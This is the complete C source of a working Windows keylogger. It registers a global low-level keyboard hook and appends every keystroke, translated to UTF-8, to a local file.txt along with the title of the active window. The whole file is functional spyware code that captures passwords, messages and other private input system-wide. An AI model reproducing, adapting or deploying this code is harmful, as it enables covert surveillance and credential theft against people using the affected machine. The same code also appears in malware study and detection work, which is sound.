#include <stdio.h>
#include <windows.h>
#include <ctype.h>
#include <string.h>

#define ENTER VK_RETURN
#define BACKSPACE VK_BACK
#define MAX_BIT 0x8000
#define MIN_BIT 0x0001
#define BUFFER_N 512

char last_window_name[BUFFER_N] = {};
bool first = true;

int getCurrenlyActiveWindow(char* buffer, int len);

LRESULT CALLBACK callback_func(int nCode, WPARAM wParam, LPARAM lParam) {
    int wParamCode = (int) wParam;
    if (wParamCode == 256 || wParamCode == WM_SYSKEYDOWN) { // only when the key is pressed

        char active_window_name[BUFFER_N] = {};
        getCurrenlyActiveWindow(active_window_name, BUFFER_N);
        bool newWindow = false;

        if (strcmp(last_window_name, active_window_name) != 0) {
            newWindow = true;
        }

        unsigned int vkCode = (int) ((KBDLLHOOKSTRUCT *) lParam)->vkCode;
        unsigned int scanCode = (int) ((KBDLLHOOKSTRUCT *) lParam)->scanCode;
        BYTE keyboardState[BUFFER_N];
        GetKeyboardState(keyboardState);

        int keys[] = {VK_SHIFT, VK_LSHIFT, VK_RSHIFT, VK_CONTROL, VK_LCONTROL, VK_RCONTROL, VK_MENU, VK_LMENU, VK_RMENU};
        for (int i = 0; i < sizeof(keys) / sizeof(keys[0]); i++) {
            int vk = keys[i];
            keyboardState[vk] = (GetAsyncKeyState(vk) & MAX_BIT) ? 0x80 : 0;
        }

        bool isShift = false;
        bool isCapsLock = false;
        if (GetAsyncKeyState(VK_SHIFT) & MAX_BIT || GetAsyncKeyState(VK_LSHIFT) & MAX_BIT || GetAsyncKeyState(VK_RSHIFT) & MAX_BIT) {
            isShift = true;
        }
        if (GetKeyState(VK_CAPITAL) & MIN_BIT) {
            isCapsLock = true;
        }

        bool isCapitalLetter = isShift ^ isCapsLock; // XOR

        WORD translatedChar[4] = {};
        char utf8_char[16] = {};

        if (vkCode == ENTER) {
            strcpy(utf8_char, "\n");
        }

        else if (vkCode == BACKSPACE) {
            strcpy(utf8_char, "BACKSPACE");
        }

        else {
            HWND activeWindow = GetForegroundWindow();
            if (activeWindow == NULL) {
                return CallNextHookEx(NULL, nCode, wParam, lParam);
            }
            DWORD threadId = GetWindowThreadProcessId(activeWindow, NULL);
            HKL layout = GetKeyboardLayout(threadId);

            int result = ToUnicodeEx(vkCode, scanCode, keyboardState, translatedChar, 4, 0x04, layout);
            if (result > 0) {
                WideCharToMultiByte(CP_UTF8, 0, translatedChar, result, utf8_char, sizeof(utf8_char) - 1, NULL, NULL);
            } else {
                utf8_char[0] = '\0';
            }

            if (isCapitalLetter) {
                for (int i = 0; i < strlen(utf8_char); i++) {
                    utf8_char[i] = toupper(utf8_char[i]);
                }
            }
        }

        FILE *file = fopen("file.txt", "a");
        if (file == NULL) {
            printf("File could not be opened!\n");
            return CallNextHookEx(NULL, nCode, wParam, lParam);
        }

        fseek(file, 0, SEEK_END);
        if (ftell(file) == 0) {
            unsigned char bom[] = {0xEF, 0xBB, 0xBF};
            fwrite(bom, sizeof(unsigned char), 3, file);
        }

        if (newWindow) {
            char text[BUFFER_N] = {};
            if (first) {
                snprintf(text, sizeof(text), "WINDOW_NAME: %s\n", active_window_name);
                first = false;
            }
            else {
                snprintf(text, sizeof(text), "\n\nWINDOW_NAME: %s\n", active_window_name);
            }
            fwrite(text, sizeof(char), strlen(text), file);
        }
        fwrite(utf8_char, strlen(utf8_char), 1, file);
        fclose(file);

        strcpy(last_window_name, active_window_name);
    }

    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

int getCurrenlyActiveWindow(char* buffer, int len) {
    HWND activeWindow = GetForegroundWindow();
    if (activeWindow == NULL) {
        return 0;
    }
    WCHAR wide_buffer[BUFFER_N] = {};
    GetWindowTextW(activeWindow, wide_buffer, BUFFER_N);
    WideCharToMultiByte(CP_UTF8, 0, wide_buffer, -1, buffer, len, NULL, NULL);

    return 0;
}

int main() {
    HHOOK global_hook = SetWindowsHookExA(13, callback_func, NULL, 0); // 13 = WH_KEYBOARD_LL
    printf("Global hook registered\n");

    struct tagMSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    UnhookWindowsHookEx(global_hook);
    printf("Successfully unhooked global hook!");

    return 0;
}